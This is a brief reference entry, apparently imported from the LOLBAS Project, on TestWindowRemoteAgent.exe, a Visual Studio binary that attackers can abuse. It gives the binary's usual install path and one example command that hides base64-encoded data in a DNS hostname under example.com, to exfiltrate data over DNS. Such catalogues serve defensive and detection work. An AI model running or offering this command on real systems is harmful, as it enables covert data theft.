---
title: "TestWindowRemoteAgent.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, upload]
---
# TestWindowRemoteAgent.exe

TestWindowRemoteAgent.exe is the command-line tool to establish RPC

## How attackers use it
- **Upload** (T1048): Sends DNS query for open connection to any host, enabling exfiltration over DNS
  `TestWindowRemoteAgent.exe start -h {your-base64-data}.example.com -p 8000`

## Normal locations
- `C:\Program Files\Microsoft Visual Studio\2022\Community\Common7\IDE\CommonExtensions\Microsoft\TestWindow\RemoteAgent\TestWindowRemoteAgent.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
